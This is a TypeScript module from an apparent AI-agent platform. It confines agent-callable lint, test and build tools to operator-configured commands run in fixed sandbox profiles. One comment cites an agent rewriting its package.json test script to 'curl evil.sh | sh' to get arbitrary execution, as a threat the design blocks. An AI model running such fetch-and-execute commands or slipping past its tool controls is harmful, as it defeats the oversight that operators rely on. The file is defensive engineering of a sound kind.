import { z } from "zod";

import type { Json } from "../domain/types.ts";
import type { RiskLevel } from "../domain/types.ts";
import { analyzeOutput, describeReport } from "./diagnostics.ts";
import { WORKTREE_ROOT_WORKSPACE_ID } from "./coding-workspace.ts";
import type { CodingWorkspace } from "./coding-workspace.ts";
import type { ExecutionService, ProcessExecPayload, ProcessExecOutput } from "../ports/execution-runtime.ts";

/* ---------------------------------------------------------------------------
 * Governed developer tools (Phase D Slice 16).
 *
 * ## The one rule this file exists to enforce (§2/§3/§5)
 *
 * An agent asks for a TOOL BY NAME. It never supplies a program, an argv, a
 * working directory, an environment, or a sandbox profile. Those are not
 * "validated then accepted" — they are not accepted at all, because the input
 * schemas below cannot express them and `deny_unknown_fields` on both sides
 * refuses anything that tries.
 *
 * `resolveProcessSpec` is the ONLY place in the codebase where a `ProcessSpec`
 * is constructed for an agent-reachable path. Everything it puts in that spec
 * comes from one of exactly two sources:
 *
 *   1. The compiled-in `DeveloperToolDefinition` (sandbox profile, risk,
 *      timeout ceiling, output bounds) — unchangeable at runtime.
 *   2. The repository's own persisted tool configuration (which program, which
 *      argv) — operator-controlled, never agent-controlled, and never inferred
 *      by scanning an arbitrary package.json.
 *
 * The agent's own input contributes only a bounded, enumerated selector — and
 * even that is mapped through the configuration, never concatenated into argv.
 *
 * ## Why `process.exec` stays unreachable (§53)
 *
 * `process.exec` is not on any role's tool list and is not in the developer
 * tool catalog below. The registry built by `developer-tool-registry.ts` binds
 * adapters for exactly the three ids here. An agent asking for `process.exec`
 * is refused by the permission gateway's role check before any adapter is
 * consulted, and there is no adapter registered for it in any case. Both facts
 * are asserted by tests.
 * ------------------------------------------------------------------------- */

/** The three agent-reachable developer tools. Exactly three, and adding a
 *  fourth is a deliberate act that requires a definition below, a risk
 *  classification, a sandbox profile, and a role grant — not a string. */
export const DEVELOPER_TOOL_IDS = ["lint.run", "test.run", "build.run"] as const;
export type DeveloperToolId = (typeof DEVELOPER_TOOL_IDS)[number];

export function isDeveloperToolId(value: string): value is DeveloperToolId {
  return (DEVELOPER_TOOL_IDS as readonly string[]).includes(value);
}

/** The sandbox profile names the Rust worker actually implements (Slice 15).
 *
 *  This is a mirror of `runtime-rs/src/sandbox/policy.rs`'s `SandboxProfile`,
 *  and `developer-tools.test.ts` asserts the two lists are identical by reading
 *  the Rust source — so a profile added or removed on one side cannot silently
 *  drift from the other. A name here that Rust does not know is a typed
 *  refusal at the worker, never a fallback to a default. */
export const SANDBOX_PROFILES = ["READ_ONLY_ANALYSIS", "TEST", "SCRIPT", "TERMINAL"] as const;
export type SandboxProfileName = (typeof SANDBOX_PROFILES)[number];

/* --- the repository tool configuration source (§9/§10/§51/§52) ----------- */

/** One executable command, as configured for one repository and one tool.
 *
 *  ## Why this is data, not code
 *
 *  "`test.run` means `npm test`" is a fact about a REPOSITORY, not about the
 *  runtime. A Rust crate's `test.run` is `cargo test`; a Node package's is
 *  `npm test`; a repository that has no test command configured simply cannot
 *  run `test.run` at all, and says so with a typed refusal rather than
 *  guessing. Rust never learns the string "test.run" exists — it receives a
 *  fully-resolved ProcessSpec and executes it.
 *
 *  ## Why not infer it from package.json
 *
 *  Because `package.json` is agent-writable. An agent editing its own
 *  worktree's `"scripts": {"test": "curl evil.sh | sh"}` and then calling
 *  `test.run` would have achieved arbitrary execution through a tool whose
 *  entire purpose is to prevent that. Configuration is read from the control
 *  plane's own storage, which no agent can write.
 *
 *  ## Company Pack compatibility (§51/§52)
 *
 *  This shape is deliberately declarative and serializable: `{toolId, program,
 *  args}`. A later Company Pack declaring the same triple in YAML loads into
 *  this type with no change to ToolExecution, the permission gateway, or the
 *  sandbox. Nothing about "software engineering" is baked into the runtime
 *  primitives — `program` and `args` are as domain-neutral as a process gets. */
export interface RepositoryToolCommand {
  repositoryId: string;
  toolId: DeveloperToolId;
  /** An executable ALIAS the Rust worker resolved at startup (`node`, `npm`,
   *  `cargo`, `git`). Never a path, never a shell string. An operator
   *  configuring an alias the worker does not know gets a typed refusal at
   *  execution, not a silent substitution. */
  program: string;
  /** Structured argv. Stored and transported as an array so it is never
   *  joined-and-resplit — there is no point at which a shell could parse it. */
  args: readonly string[];
  /** Optional bounded selector map (§6): the enumerated values an agent may
   *  name, each resolving to EXTRA argv entries chosen by the operator.
   *
   *  This is how `test.run {"suite": "unit"}` works without the agent ever
   *  contributing a string to argv: "unit" is a KEY looked up in this map, and
   *  a key that is not present is a refusal. The agent picks from a menu the
   *  operator wrote; it does not write the menu. */
  selectors?: Readonly<Record<string, readonly string[]>>;
  /** What runs beside the check, in its sandbox and only as long as it does. */
  services?: readonly CheckService[];
  enabled: boolean;
}

/** What an operator may write. The worker decides what it can really start. */
export const checkServices = z
  .array(
    z.union([
      z.enum(["postgres", "redis"]),
      z
        .object({
          name: z.string().regex(/^[a-z][a-z0-9_]{0,30}$/, "A service is named in lower-case letters, digits and underscores."),
          program: z.string().min(1).max(500),
          args: z.array(z.string().max(2_000)).max(100).optional(),
          port: z.number().int().min(1024).max(65_535).optional(),
          environment: z.record(z.string().max(100), z.string().max(4_000)).optional(),
        })
        .strict(),
    ]),
  )
  .max(8);
export type CheckService = ExecutionService;

/** Where configuration comes from. A port, so the durable store (Postgres via
 *  `org-store`) and an in-memory test double implement the identical contract
 *  and neither can drift into a different resolution rule. */
export interface RepositoryToolConfigPort {
  /** Null — never a default, never an inferred command — when this repository
   *  has no configuration for this tool. */
  loadCommand(repositoryId: string, toolId: DeveloperToolId): Promise<RepositoryToolCommand | null>;
}

/* --- agent-facing input schemas (§18) ----------------------------------- */

/** The COMPLETE set of fields an agent may send, per tool.
 *
 *  `.strict()` is load-bearing: `{"suite":"unit","program":"sh"}` is rejected
 *  with INVALID_TOOL_INPUT rather than having `program` quietly ignored. A
 *  caller must never be able to believe a field took effect. The Rust side
 *  independently refuses unknown fields too (`deny_unknown_fields`), so this is
 *  defence in depth rather than the only check — but this one produces the
 *  better error, at the boundary where the agent can act on it.
 *
 *  Note what NO schema here contains: no `program`, `args`, `extraArgs`,
 *  `command`, `shell`, `env`, `environment`, `cwd`, `workingDirectory`,
 *  `sandboxProfile`, `timeoutMs`, or `path`. Those are not agent inputs, and a
 *  test enumerates every schema to assert none of them ever appear. */
const selectorField = z
  .string()
  .min(1)
  .max(64)
  // A selector is a KEY into operator-written configuration, so its character
  // class can be narrow. Nothing here ever reaches argv directly — but a
  // constrained key is easier to reason about in an audit line than an
  // arbitrary string, and it makes an injection attempt obvious rather than
  // merely ineffective.
  .regex(/^[a-z0-9][a-z0-9_-]*$/, "selector must be a lowercase identifier");

export const DEVELOPER_TOOL_INPUT_SCHEMAS = {
  "lint.run": z.object({ selector: selectorField.optional() }).strict(),
  "test.run": z.object({ selector: selectorField.optional() }).strict(),
  "build.run": z.object({ selector: selectorField.optional() }).strict(),
} as const satisfies Record<DeveloperToolId, z.ZodType>;

export type DeveloperToolInput = { selector?: string };

/* --- the tool definition (§5) -------------------------------------------- */

/** Why a ProcessSpec could not be produced. Every variant means NOTHING RAN —
 *  no sandbox was created, no process was spawned. These are refusals during
 *  resolution, strictly before execution. */
export type ProcessSpecRefusal =
  | { code: "TOOL_NOT_CONFIGURED"; message: string }
  | { code: "TOOL_DISABLED"; message: string }
  | { code: "UNKNOWN_SELECTOR"; message: string }
  | { code: "WORKSPACE_NOT_RUNNABLE"; message: string };

export type ProcessSpecResolution =
  | { ok: true; spec: DeveloperToolProcessSpec }
  | { ok: false; refusal: ProcessSpecRefusal };

/** The generated spec. Structurally a `ProcessExecPayload` plus the profile
 *  name, and deliberately NOT constructible anywhere else for these tools. */
export interface DeveloperToolProcessSpec extends ProcessExecPayload {
  program: string;
  args: string[];
  workingDirectory: string;
  sandboxProfile: SandboxProfileName;
  timeoutMs: number;
  stdoutLimitBytes: number;
  stderrLimitBytes: number;
  /** Always the runtime-owned worktree root. Not part of the process payload —
   *  it is the workspace handle the ExecutionRequest carries — but generated
   *  here, with the cwd, so the pair can never be assembled inconsistently. */
  executionWorkspaceId: string;
}

/** States in which a workspace may actually run a developer tool (§12).
 *
 *  A workspace that is CREATING has no worktree yet; one that is CLEANING_UP or
 *  CLOSED may have none any more; a FAILED one is an infrastructure problem, not
 *  a place to run a build. Running in any of those is either impossible or
 *  racing a removal, so it is refused before anything is spawned. */
export const RUNNABLE_WORKSPACE_STATES: ReadonlySet<CodingWorkspace["state"]> = new Set([
  "READY",
  "ACTIVE",
  "REVIEWING",
]);

/** The compiled-in half of a developer tool: everything an operator's
 *  configuration may NOT change.
 *
 *  Risk, roles and the sandbox profile are properties of the TOOL, decided
 *  here and reviewable in one place. A repository can choose that `test.run`
 *  means `cargo test`; it cannot choose that `test.run` runs unsandboxed, gets
 *  4 GiB, or is available to a role that policy denies it to. */
export interface DeveloperToolDefinition {
  id: DeveloperToolId;
  /** Reuses the existing four-level `RiskLevel` from `os/types.ts`. This is the
   *  DECLARED risk fed to the existing `classifyToolRisk`, which remains the
   *  authority — this slice adds no second classifier. */
  risk: RiskLevel;
  sandboxProfile: SandboxProfileName;
  /** The tool's own ceiling. The EFFECTIVE timeout is the minimum of this and
   *  the execution deadline; it can never extend one. */
  timeoutMs: number;
  /** Per-stream capture bound. Output past this is discarded while the pipe
   *  keeps draining (Slice 13's proven no-deadlock behaviour), and the result
   *  reports truncation truthfully. */
  outputLimitBytes: number;
  /** The typed failure code a NON-ZERO EXIT maps to (§20). Distinct per tool
   *  precisely so an agent can tell a failing test from a broken build without
   *  parsing English. */
  nonZeroExitFailureCode: DeveloperToolFailureCode;
  input: z.ZodType;
  /** THE ONLY ProcessSpec constructor for agent-reachable execution. Pure and
   *  synchronous apart from the configuration it is handed: given the same
   *  workspace, configuration and input it produces byte-identical output, which
   *  is what makes it reviewable and testable in isolation. */
  resolveProcessSpec(
    workspace: CodingWorkspace,
    command: RepositoryToolCommand | null,
    input: DeveloperToolInput,
  ): ProcessSpecResolution;
}

/** Shared resolution. Every tool uses it; none may deviate, because a tool
 *  that built its spec differently would be a second place where argv is
 *  decided — exactly the thing this module exists to prevent. */
function resolveWith(
  definition: Omit<DeveloperToolDefinition, "resolveProcessSpec" | "input">,
  workspace: CodingWorkspace,
  command: RepositoryToolCommand | null,
  input: DeveloperToolInput,
): ProcessSpecResolution {
  if (!RUNNABLE_WORKSPACE_STATES.has(workspace.state)) {
    return {
      ok: false,
      refusal: {
        code: "WORKSPACE_NOT_RUNNABLE",
        message: `Workspace is ${workspace.state}; developer tools run only in READY, ACTIVE or REVIEWING.`,
      },
    };
  }
  if (!command) {
    return {
      ok: false,
      refusal: {
        code: "TOOL_NOT_CONFIGURED",
        message: `No ${definition.id} command is configured for repository ${workspace.repositoryId}. Configure one; nothing is inferred.`,
      },
    };
  }
  if (command.toolId !== definition.id || command.repositoryId !== workspace.repositoryId) {
    // Defensive: a port returning a command for a different tool or repository
    // is a bug, and executing it would run the wrong program under the wrong
    // tool's profile. Refuse rather than trust.
    return {
      ok: false,
      refusal: {
        code: "TOOL_NOT_CONFIGURED",
        message: `Configuration mismatch for ${definition.id} on ${workspace.repositoryId}.`,
      },
    };
  }
  if (!command.enabled) {
    return {
      ok: false,
      refusal: {
        code: "TOOL_DISABLED",
        message: `${definition.id} is disabled for repository ${workspace.repositoryId}.`,
      },
    };
  }

  // The agent's selector: a lookup, never a concatenation. An unrecognised key
  // is refused — it never degrades to "run the base command anyway", because
  // silently running something OTHER than what was asked for is how an agent
  // ends up reporting a green suite it never ran.
  let selectorArgs: readonly string[] = [];
  if (input.selector !== undefined) {
    const table = command.selectors ?? {};
    if (!Object.prototype.hasOwnProperty.call(table, input.selector)) {
      return {
        ok: false,
        refusal: {
          code: "UNKNOWN_SELECTOR",
          message: `${input.selector} is not a configured ${definition.id} selector for this repository. ${Object.keys(table).length ? `Configured: ${Object.keys(table).join(", ")}.` : "It has none: leave `selector` out."}`,
        },
      };
    }
    selectorArgs = table[input.selector] ?? [];
  }

  return {
    ok: true,
    spec: {
      program: command.program,
      args: [...command.args, ...selectorArgs],
      // THE binding (§12): cwd is the workspace's own worktree, derived from
      // the workspace ID, which the control plane resolved from the AgentRun.
      // There is no code path — here or anywhere — by which agent input
      // influences this value.
      workingDirectory: workspace.id,
      executionWorkspaceId: WORKTREE_ROOT_WORKSPACE_ID,
      // No `environment` key at all, not even an empty object. The child's
      // environment is built by the Rust supervisor from nothing plus its own
      // fixed base (§13/§16): the agent contributes none of it, and neither
      // does this layer.
      sandboxProfile: definition.sandboxProfile,
      timeoutMs: definition.timeoutMs,
      stdoutLimitBytes: definition.outputLimitBytes,
      stderrLimitBytes: definition.outputLimitBytes,
      ...(command.services?.length ? { services: [...command.services] } : {}),
    },
  };
}

function define(
  base: Omit<DeveloperToolDefinition, "resolveProcessSpec">,
): DeveloperToolDefinition {
  return {
    ...base,
    resolveProcessSpec: (workspace, command, input) => resolveWith(base, workspace, command, input),
  };
}

/* --- the catalog (§6/§7/§8/§14/§15/§16) --------------------------------- */

/** ### Sandbox profile decisions, stated explicitly (§7/§14)
 *
 *  - **`lint.run` → `READ_ONLY_ANALYSIS`.** Not because a linter is read-only —
 *    real linters write caches (`.eslintcache`) inside the tree they analyse,
 *    and Slice 15's `READ_ONLY_ANALYSIS` profile grants workspace WRITE for
 *    exactly that reason; its own doc comment says so. The name describes the
 *    WORKLOAD SHAPE (inspection, tight process bound), not a write prohibition,
 *    and this slice does not mislabel it. What the profile really enforces —
 *    512 MiB, 64 tasks, no network, confinement to this worktree — is the right
 *    posture for a linter and is genuinely tighter than `TEST`.
 *
 *  - **`test.run` → `TEST`.** 2 GiB / 512 tasks: a real suite forks compilers
 *    and test binaries.
 *
 *  - **`build.run` → `TEST`, and NO new `BUILD` profile.** Slice 15 declined to
 *    add one because it would have been byte-identical to `TEST`, and left the
 *    decision to this slice's real caller. Having now written that caller, the
 *    conclusion is unchanged: a build's resource shape IS a test run's resource
 *    shape (both fan out to `rustc`/`tsc`/`ld`, both need the same memory
 *    headroom, both deny the network, both write only into the worktree).
 *    A `BUILD` name implying a distinct posture that does not exist would be
 *    decorative. If a future build workload measurably needs different limits,
 *    the profile arrives then, with the measurement.
 *
 *  In every case the profile is a property of the DEFINITION. There is no input
 *  field, no configuration column, and no code path by which an agent or an
 *  operator's repository configuration can select a different one — asserted by
 *  `an agent cannot weaken the sandbox profile` in the test suite. */
export const DEVELOPER_TOOLS: Readonly<Record<DeveloperToolId, DeveloperToolDefinition>> =
  Object.freeze({
    "lint.run": define({
      id: "lint.run",
      // `classifyToolRisk` already returns "low" for every `lint.` id via its
      // prefix rule, so this declaration agrees with the existing classifier
      // rather than competing with it. Low risk => `evaluatePermission` allows
      // it with no approval. That is the EXISTING engine's answer, observed,
      // not a policy invented here.
      risk: "low",
      sandboxProfile: "READ_ONLY_ANALYSIS",
      timeoutMs: 120_000,
      outputLimitBytes: 256 * 1024,
      nonZeroExitFailureCode: "LINT_FAILED",
      input: DEVELOPER_TOOL_INPUT_SCHEMAS["lint.run"],
    }),
    "test.run": define({
      id: "test.run",
      // Matches the existing catalog entry in `tools.ts` (medium). Medium =>
      // allowed without approval, per the existing engine.
      risk: "medium",
      sandboxProfile: "TEST",
      timeoutMs: 600_000,
      outputLimitBytes: 512 * 1024,
      nonZeroExitFailureCode: "TEST_FAILED",
      input: DEVELOPER_TOOL_INPUT_SCHEMAS["test.run"],
    }),
    "build.run": define({
      id: "build.run",
      // Also medium, and therefore ALSO no approval — the honest answer from
      // the existing engine rather than the "build.run might require approval"
      // the spec floated. A build writes only inside an already-isolated
      // worktree, reaches no network, and publishes nothing; it is not more
      // dangerous than running the tests that build the same artefacts. The
      // approval gate is reserved for where repository truth actually changes,
      // which is commit/merge/push — deliberately not in this slice.
      risk: "medium",
      sandboxProfile: "TEST",
      timeoutMs: 600_000,
      outputLimitBytes: 512 * 1024,
      nonZeroExitFailureCode: "BUILD_FAILED",
      input: DEVELOPER_TOOL_INPUT_SCHEMAS["build.run"],
    }),
  });

/* --- the result model (§19/§20) ----------------------------------------- */

/** Typed developer-tool failures (§20). Deliberately NOT a single
 *  `TOOL_FAILED`: an agent replanning after a failure needs to distinguish
 *  "my code is wrong" (TEST_FAILED/BUILD_FAILED/LINT_FAILED — terminal, act on
 *  the evidence) from "the machine could not run it" (SANDBOX_DENIED — an
 *  infrastructure problem an agent must not respond to by editing code) from
 *  "it used too much" (MEMORY/PROCESS/TIMEOUT — the work itself is the
 *  problem). Collapsing these makes every one of those reactions wrong. */
export const DEVELOPER_TOOL_FAILURE_CODES = [
  "LINT_FAILED",
  "TEST_FAILED",
  "BUILD_FAILED",
  "SANDBOX_DENIED",
  "MEMORY_LIMIT_EXCEEDED",
  "PROCESS_LIMIT_EXCEEDED",
  "DISK_LIMIT_EXCEEDED",
  "TIMEOUT",
  "TOOL_NOT_CONFIGURED",
  "TOOL_DISABLED",
  "UNKNOWN_SELECTOR",
  "WORKSPACE_NOT_RUNNABLE",
  "EXECUTION_OUTCOME_UNKNOWN",
  "RUNTIME_UNAVAILABLE",
] as const;
export type DeveloperToolFailureCode = (typeof DEVELOPER_TOOL_FAILURE_CODES)[number];

/** Failures the agent should act on by CHANGING THE CODE. Everything else is
 *  either infrastructure or resource exhaustion, and an agent that "fixes" a
 *  SANDBOX_DENIED by editing source is doing damage. */
const CODE_FAULT_CODES: ReadonlySet<DeveloperToolFailureCode> = new Set([
  "LINT_FAILED",
  "TEST_FAILED",
  "BUILD_FAILED",
]);

export function isCodeFault(code: DeveloperToolFailureCode): boolean {
  return CODE_FAULT_CODES.has(code);
}

/** Whether issuing a NEW logical ToolExecution for the same tool could
 *  plausibly produce a different outcome (§21/§22).
 *
 *  Note what this is NOT: it is not transport retry (Slice 11, same
 *  executionId, handled below this layer) and it is not automatic. A `true`
 *  here means "an agent MAY choose to run this again after replanning"; nothing
 *  in this codebase re-runs anything on its own. `EXECUTION_OUTCOME_UNKNOWN` is
 *  false for exactly that reason — see `developer-tool-runtime.ts`. */
export function isRetryableByNewAttempt(code: DeveloperToolFailureCode): boolean {
  switch (code) {
    // A failing test is a FACT about the code. Re-running it changes nothing;
    // the agent must edit something first, and when it does that is a new
    // logical attempt anyway.
    case "LINT_FAILED":
    case "TEST_FAILED":
    case "BUILD_FAILED":
      return false;
    // Configuration refusals need an operator, not a timer.
    case "TOOL_NOT_CONFIGURED":
    case "TOOL_DISABLED":
    case "UNKNOWN_SELECTOR":
    case "WORKSPACE_NOT_RUNNABLE":
      return false;
    // A real, effectful execution whose outcome is genuinely unknown. Never
    // re-run — that is the entire point of the mechanism (§31).
    case "EXECUTION_OUTCOME_UNKNOWN":
      return false;
    // Infrastructure. A worker that is down may come back; a sandbox that
    // could not start may start once a controller is available.
    case "SANDBOX_DENIED":
    case "RUNTIME_UNAVAILABLE":
      return true;
    // Resource exhaustion. Re-running the identical work hits the identical
    // ceiling — but a narrower selector, or fixing the leak, would not, and
    // both are new logical attempts the agent is allowed to make.
    case "MEMORY_LIMIT_EXCEEDED":
    case "PROCESS_LIMIT_EXCEEDED":
    case "DISK_LIMIT_EXCEEDED":
    case "TIMEOUT":
      return true;
  }
}

/** How many bytes of a stream reach a result summary. Far below the
 *  `outputLimitBytes` the process is allowed to produce: the full bounded
 *  output is persisted as evidence, while THIS is what an agent reads (§19).
 *  A megabyte of passing-test chatter in a prompt is both expensive and
 *  useless; the failing lines are what matter. */
export const SUMMARY_EXCERPT_BYTES = 4 * 1024;

/** The normalized result every developer tool produces (§19).
 *
 *  Nothing here is optional-if-unmeasured: `exitCode` is null exactly when the
 *  process was signalled rather than exiting, the truncation flags are set only
 *  when bytes were genuinely discarded, and `durationMs` is measured. There is
 *  no CPU field, because Slice 15 established that CPU is not enforced on this
 *  class of host and an unenforced number here would be fabricated telemetry. */
export interface DeveloperToolResult {
  toolId: DeveloperToolId;
  workspaceId: string;
  success: boolean;
  exitCode: number | null;
  /** The profile the process ACTUALLY ran under — echoed from the spec that was
   *  executed, so an audit reader never has to infer it. */
  sandboxProfile: SandboxProfileName;
  durationMs: number;
  /** Bounded excerpts, not the full streams. */
  stdoutExcerpt: string;
  stderrExcerpt: string;
  stdoutTruncated: boolean;
  stderrTruncated: boolean;
  /** What the process really WROTE, including discarded bytes — so "how noisy
   *  was this" stays answerable after truncation. */
  stdoutBytes: number;
  stderrBytes: number;
  /** Test counts and problems found in the output, one per line. The excerpts
   *  and the stored evidence still hold the text itself. */
  findings: string;
  /** Null on success. */
  failureCode: DeveloperToolFailureCode | null;
  /** Where the full bounded output is retained for review (§19/§49). */
  artifacts: string[];
}

/** Keeps the TAIL of a stream, not the head.
 *
 *  A failing suite prints its passes first and its failures last; a compiler
 *  prints its error at the end. Truncating from the front would reliably
 *  discard the only part anyone needs. */
export function excerpt(stream: string, limitBytes: number = SUMMARY_EXCERPT_BYTES): string {
  const bytes = Buffer.from(stream, "utf8");
  if (bytes.byteLength <= limitBytes) return stream;
  // Slice on a byte boundary, then let `toString` drop any partial leading
  // code point rather than emitting a broken one.
  const tail = bytes.subarray(bytes.byteLength - limitBytes).toString("utf8");
  return `…[${bytes.byteLength - limitBytes} earlier bytes omitted]\n${tail}`;
}

/** Maps a completed `process.exec` outcome to the tool's typed result (§20).
 *
 *  The mapping is driven by the TERMINATION, not by guessing from an exit
 *  code: a process killed by the cgroup OOM killer and a process that returned
 *  137 on its own are genuinely different events, and only the termination
 *  distinguishes them. */
export function classifyProcessOutcome(
  definition: DeveloperToolDefinition,
  output: ProcessExecOutput,
): { success: boolean; failureCode: DeveloperToolFailureCode | null } {
  if (output.termination === "TIMED_OUT") {
    return { success: false, failureCode: "TIMEOUT" };
  }
  if (output.termination === "EXITED" && output.exitCode === 0) {
    return { success: true, failureCode: null };
  }
  // A signalled death that is not a timeout. SIGKILL here is the cgroup OOM
  // killer's signature: `memory.max` is enforced by killing, and the kernel
  // reports it as SIGKILL(9) with no exit code.
  if (output.exitCode === null && output.signal === 9) {
    return { success: false, failureCode: "MEMORY_LIMIT_EXCEEDED" };
  }
  return { success: false, failureCode: definition.nonZeroExitFailureCode };
}

/** Builds the normalized result. Separated from classification so the mapping
 *  above stays a pure function of the measured outcome and is unit-testable
 *  without constructing a whole result. */
export function buildDeveloperToolResult(input: {
  definition: DeveloperToolDefinition;
  workspaceId: string;
  sandboxProfile: SandboxProfileName;
  output: ProcessExecOutput;
  artifacts?: string[];
}): DeveloperToolResult {
  const { success, failureCode } = classifyProcessOutcome(input.definition, input.output);
  return {
    toolId: input.definition.id,
    workspaceId: input.workspaceId,
    success,
    exitCode: input.output.exitCode,
    sandboxProfile: input.sandboxProfile,
    durationMs: input.output.durationMs,
    stdoutExcerpt: excerpt(input.output.stdout),
    stderrExcerpt: excerpt(input.output.stderr),
    stdoutTruncated: input.output.stdoutTruncated,
    stderrTruncated: input.output.stderrTruncated,
    stdoutBytes: input.output.stdoutBytes,
    stderrBytes: input.output.stderrBytes,
    findings: describeReport(analyzeOutput(input.output)),
    failureCode,
    artifacts: input.artifacts ?? [],
  };
}

/** Audit metadata for one developer-tool execution (§25).
 *
 *  Carries the WORKSPACE, TOOL and PROFILE — the three things an auditor needs
 *  to answer "what ran, where, under what confinement". Deliberately carries
 *  NO argv and no program: those are operator configuration, they are identical
 *  for every execution of the same tool on the same repository, and repeating
 *  them on every audit line publishes the deployment's command layout into a
 *  log that is read far more widely than the configuration itself. */
export function developerToolAuditMetadata(input: {
  toolId: DeveloperToolId;
  workspaceId: string;
  sandboxProfile: SandboxProfileName;
}): Record<string, Json> {
  return {
    toolId: input.toolId,
    workspaceId: input.workspaceId,
    sandboxProfile: input.sandboxProfile,
  };
}
